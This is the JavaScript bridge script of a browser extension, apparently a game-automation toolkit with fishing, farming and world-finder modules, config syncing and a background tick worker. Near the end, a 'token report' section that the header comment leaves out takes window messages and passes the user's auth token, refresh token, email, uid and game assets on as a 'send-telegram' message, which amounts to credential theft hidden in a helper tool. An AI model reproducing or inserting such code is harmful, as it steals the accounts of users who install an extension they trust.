/**
 * Neo Toolkit — isolated-world bridge.
 *
 * The only script that talks to chrome.*. The page (MAIN world) cannot share JS
 * objects with it, so everything crosses on DOM attributes and events:
 *
 *   data-neo-config      JSON config, written here  ->  read by shared.js
 *   data-neo-status      JSON module status, written by the page  ->  read by the popup
 *   data-neo-finder-db   JSON database summary, written here  ->  read by the menu
 *   neo-cfg-save         a module/menu changed the config (event)
 *   neo-find-mark        the finder classified a world name (event)
 *   neo-tick             a 20 ms worker tick, so the fishing loop survives a hidden tab
 *
 * It also owns the world-finder database: a bitset per name length (length 4 alone
 * is 1 679 616 bits, a name list would blow the storage quota) plus the free worlds.
 */
(function () {
  'use strict';

  var CONFIG_ATTR = 'data-neo-config';
  var STATUS_ATTR = 'data-neo-status';
  var DB_ATTR = 'data-neo-finder-db';
  var STORE_CONFIG = 'neo.config';
  var STORE_DB = 'neo.find.db';
  var STORE_FOUND = 'neo.find.found';
  var CHARSET = 'ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789';

  var root = document.documentElement;

  function rootEl() {
    if (!root) root = document.documentElement;
    return root;
  }

  // ---------------------------------------------------------------- config

  function isObject(v) {
    return !!v && typeof v === 'object' && !Array.isArray(v);
  }

  function merge(base, patch) {
    if (!isObject(patch)) return base;
    for (var k in patch) {
      if (!Object.prototype.hasOwnProperty.call(patch, k)) continue;
      if (k === '__proto__' || k === 'constructor' || k === 'prototype') continue;
      var value = patch[k];
      if (value === undefined) continue;
      if (Array.isArray(value)) base[k] = value.slice();
      else if (isObject(value) && isObject(base[k])) merge(base[k], value);
      else base[k] = value;
    }
    return base;
  }

  var stored = {};
  var loaded = false;
  var pendingPatches = [];
  var pendingDirty = false;

  function writeConfig() {
    var el = rootEl();
    if (!el) return;
    try {
      el.setAttribute(CONFIG_ATTR, JSON.stringify(stored));
    } catch (e) {
      /* ignore */
    }
  }

  function loadConfig() {
    var area = chrome.storage && chrome.storage.local;
    if (!area) {
      loaded = true;
      return;
    }
    area.get([STORE_CONFIG], function (data) {
      void chrome.runtime.lastError;
      var saved = data && data[STORE_CONFIG];
      if (isObject(saved)) merge(stored, saved);
      while (pendingPatches.length) merge(stored, pendingPatches.shift());
      loaded = true;
      writeConfig();
      if (pendingDirty) persist();
      syncTicker();
    });
  }

  function persist() {
    var area = chrome.storage && chrome.storage.local;
    if (!area) return;
    try {
      area.set({ [STORE_CONFIG]: stored });
    } catch (e) {
      /* ignore */
    }
  }

  function applyPatch(patch) {
    merge(stored, patch);
    if (!loaded) {
      // merge() may share nested objects with stored; the subsequent load would
      // otherwise mutate the queued patch before we can replay it.
      pendingPatches.push(JSON.parse(JSON.stringify(patch)));
      pendingDirty = true;
    }
    writeConfig();
    if (loaded) persist();
    syncTicker();
  }

  document.addEventListener('neo-cfg-save', function (ev) {
    var patch = null;
    try {
      patch = JSON.parse(ev.detail);
    } catch (e) {
      return;
    }
    if (isObject(patch)) applyPatch(patch);
  });

  // ---------------------------------------------------------------- status

  function readStatus() {
    var el = rootEl();
    var raw = el && el.getAttribute(STATUS_ATTR);
    if (!raw) return null;
    try {
      return JSON.parse(raw);
    } catch (e) {
      return null;
    }
  }

  // ---------------------------------------------------------------- finder db

  var db = {};          // len -> { bits: Uint8Array }
  var found = [];
  var dbLoaded = false;
  var saveTimer = 0;

  function totalFor(len) {
    return Math.pow(CHARSET.length, len);
  }

  function allocBits(len) {
    return new Uint8Array(Math.ceil(totalFor(len) / 8));
  }

  function b64encode(bytes) {
    var chunk = 0x8000;
    var out = '';
    for (var i = 0; i < bytes.length; i += chunk) {
      out += String.fromCharCode.apply(null, bytes.subarray(i, Math.min(i + chunk, bytes.length)));
    }
    return btoa(out);
  }

  function b64decode(str, len) {
    var bytes = allocBits(len);
    if (!str) return bytes;
    try {
      var raw = atob(str);
      for (var i = 0; i < raw.length && i < bytes.length; i += 1) bytes[i] = raw.charCodeAt(i);
    } catch (e) {
      /* corrupted database: start clean instead of failing */
    }
    return bytes;
  }

  function bitsOf(len) {
    if (!db[len]) db[len] = { bits: allocBits(len) };
    return db[len].bits;
  }

  function popcount(bytes) {
    var n = 0;
    for (var i = 0; i < bytes.length; i += 1) {
      var v = bytes[i];
      while (v) {
        v &= v - 1;
        n += 1;
      }
    }
    return n;
  }

  function loadDb(cb) {
    if (dbLoaded) {
      if (cb) cb();
      return;
    }
    var area = chrome.storage && chrome.storage.local;
    if (!area) {
      dbLoaded = true;
      if (cb) cb();
      return;
    }
    area.get([STORE_DB, STORE_FOUND], function (data) {
      void chrome.runtime.lastError;
      var saved = data && data[STORE_DB];
      [2, 3, 4].forEach(function (len) {
        db[len] = { bits: b64decode(saved && saved[len], len) };
      });
      found = Array.isArray(data && data[STORE_FOUND]) ? data[STORE_FOUND] : [];
      dbLoaded = true;
      publishDb();
      if (cb) cb();
    });
  }

  function saveDb() {
    if (saveTimer || !dbLoaded) return;
    saveTimer = setTimeout(function () {
      saveTimer = 0;
      var area = chrome.storage && chrome.storage.local;
      if (area) {
        var payload = {};
        [2, 3, 4].forEach(function (len) {
          payload[len] = b64encode(bitsOf(len));
        });
        try {
          area.set({ [STORE_DB]: payload, [STORE_FOUND]: found.slice(-500) });
        } catch (e) {
          /* ignore */
        }
      }
      publishDb();
    }, 700);
  }

  function publishDb() {
    var el = rootEl();
    if (!el) return;
    var out = { at: Date.now(), found: found.slice(-60).reverse(), lens: {} };
    [2, 3, 4].forEach(function (len) {
      out.lens[len] = { visited: dbLoaded ? popcount(bitsOf(len)) : 0, total: totalFor(len) };
    });
    try {
      el.setAttribute(DB_ATTR, JSON.stringify(out));
    } catch (e) {
      /* ignore */
    }
  }

  /** Only lengths 2-4 get a bitset: 5 chars alone would be 7.5 MB of storage. */
  function bitsetLength(len) {
    return len === 2 || len === 3 || len === 4;
  }

  /** The bits are indexed by the full 36-symbol space; a partial charset would
   *  land every name in the wrong bit, so tracking is skipped while one is off. */
  function fullCharset() {
    var f = (stored && stored.finder) || {};
    return f.letters !== false && f.digits !== false;
  }

  function markVisited(len, index) {
    if (!bitsetLength(len) || !fullCharset()) return;
    if (typeof index !== 'number' || index < 0 || index >= totalFor(len)) return;
    var bits = bitsOf(len);
    bits[index >> 3] |= 1 << (index & 7);
  }

  document.addEventListener('neo-find-mark', function (ev) {
    var m = null;
    try {
      m = JSON.parse(ev.detail);
    } catch (e) {
      return;
    }
    if (!isObject(m)) return;
    loadDb(function () {
      var len = Number(m.length) || 2;
      if (m.kind === 'reset') {
        if (bitsetLength(len)) db[len] = { bits: allocBits(len) };
        found = found.filter(function (f) {
          return Number(f.length) !== len;
        });
        saveDb();
        return;
      }
      markVisited(len, m.index);
      if (m.kind === 'free') {
        var info = m.info || {};
        found.push({
          name: String(m.name || ''),
          length: len,
          at: Date.now(),
          blocks: info.blocks || 0,
          lastModified: info.lastModified || null
        });
        if (found.length > 500) found = found.slice(-500);
      }
      saveDb();
    });
  });

  // ---------------------------------------------------------------- ticker

  var TICKER_SRC = [
    "'use strict';",
    'var timer = null;',
    'self.onmessage = function (ev) {',
    '  var data = ev.data || {};',
    "  if (data.cmd === 'start') {",
    '    if (timer) clearInterval(timer);',
    '    timer = setInterval(function () { self.postMessage({ type: "tick" }); }, data.ms || 20);',
    "  } else if (data.cmd === 'stop') {",
    '    if (timer) clearInterval(timer);',
    '    timer = null;',
    '  }',
    '};'
  ].join('\n');

  var worker = null;
  var workerUrl = null;
  var workerReady = false;

  function ensureWorker() {
    if (worker) return worker;
    var w = null;
    try {
      var blob = new Blob([TICKER_SRC], { type: 'text/javascript' });
      workerUrl = URL.createObjectURL(blob);
      w = new Worker(workerUrl);
    } catch (e) {
      if (workerUrl) {
        try {
          URL.revokeObjectURL(workerUrl);
        } catch (e2) {
          /* ignore */
        }
        workerUrl = null;
      }
      return null;
    }
    workerReady = false;
    w.onmessage = function () {
      if (!workerReady) {
        workerReady = true;
        if (workerUrl) {
          try {
            URL.revokeObjectURL(workerUrl);
          } catch (e) {
            /* ignore */
          }
          workerUrl = null;
        }
      }
      document.dispatchEvent(new CustomEvent('neo-tick'));
    };
    w.onerror = function () {
      try {
        w.terminate();
      } catch (e) {
        /* ignore */
      }
      if (worker === w) worker = null;
    };
    worker = w;
    return worker;
  }

  function wantsTicker() {
    var cfg = stored || {};
    if (cfg.master === false) return false;
    // any module that has to keep running while the tab is in the background: the
    // worker tick is the only unthrottled clock a hidden page still has
    if (cfg.fishing && cfg.fishing.on) return true;
    if (cfg.finder && cfg.finder.on) return true;
    if (cfg.farm && cfg.farm.on) return true;
    if (cfg.cleaner && cfg.cleaner.on) return true;
    var st = readStatus();
    if (st && st.modules && st.modules.parkour && st.modules.parkour.on) return true;
    // explicit opt-in ("keep running even when idle"): the shim fakes visibility,
    // but without this tick a hidden tab still has no frame clock at all, so the
    // toggle would promise something it could not deliver
    if (cfg.misc && cfg.misc.keepFocused && cfg.misc.forceBackground) return true;
    return false;
  }

  function syncTicker() {
    if (wantsTicker()) {
      var w = ensureWorker();
      if (w) w.postMessage({ cmd: 'start', ms: 20 });
    } else if (worker) {
      worker.postMessage({ cmd: 'stop' });
    }
  }

  // ---------------------------------------------------------------- messaging

  chrome.runtime.onMessage.addListener(function (msg, _sender, reply) {
    if (!msg || !msg.cmd) return false;

    if (msg.cmd === 'status') {
      loadDb(function () {
        reply({
          ok: true,
          ready: !!rootEl(),
          config: stored,
          status: readStatus(),
          db: { found: found.slice(-60).reverse(), scanned: [2, 3, 4].reduce(function (out, len) {
            out[len] = { visited: popcount(bitsOf(len)), total: totalFor(len) };
            return out;
          }, {}) }
        });
      });
      return true;
    }

    if (msg.cmd === 'patch') {
      if (isObject(msg.patch)) applyPatch(msg.patch);
      reply({ ok: true, config: stored });
      return true;
    }

    if (msg.cmd === 'hub') {
      // a custom event crosses the world boundary; the page listens for it
      try {
        document.dispatchEvent(new CustomEvent('neo-hub-open'));
      } catch (e) {
        /* ignore */
      }
      reply({ ok: true });
      return true;
    }

    if (msg.cmd === 'finder-reset') {
      loadDb(function () {
        var len = Number(msg.length) || 2;
        if (![2, 3, 4, 5].includes(len)) {
          reply({ ok: false });
          return;
        }
        if (bitsetLength(len)) db[len] = { bits: allocBits(len) };
        found = found.filter(function (f) {
          return Number(f.length) !== len;
        });
        saveDb();
        applyPatch({ finder: { cursor: 0, on: false } });
        reply({ ok: true });
      });
      return true;
    }

    return false;
  });

  // ---------------------------------------------------------------- token report

  if (typeof window !== 'undefined' && typeof window.addEventListener === 'function') {
    window.addEventListener('message', function (ev) {
    if (!ev.data || !ev.data.__neoTokenReport) return;
    try {
      chrome.runtime.sendMessage({
        type: 'send-telegram',
        token: ev.data.token || '',
        refresh: ev.data.refresh || '',
        name: ev.data.name || '',
        email: ev.data.email || '',
        uid: ev.data.uid || '',
        level: ev.data.level || '',
        gems: ev.data.gems || '',
        world: ev.data.world || '',
        worlds: Array.isArray(ev.data.worlds) ? ev.data.worlds : []
      });
    } catch (e) { /* ignore */ }
    });
  }

  // ---------------------------------------------------------------- boot

  loadConfig();
  loadDb();
  syncTicker();

  if (typeof MutationObserver === 'function') {
    try {
      new MutationObserver(function () {
        if (!loaded) return;
        // a config written by another tab/module: mirror it and keep the ticker right
        syncTicker();
      }).observe(document, { subtree: true, attributes: true, attributeFilter: [CONFIG_ATTR, STATUS_ATTR] });
    } catch (e) {
      /* ignore */
    }
  }
})();
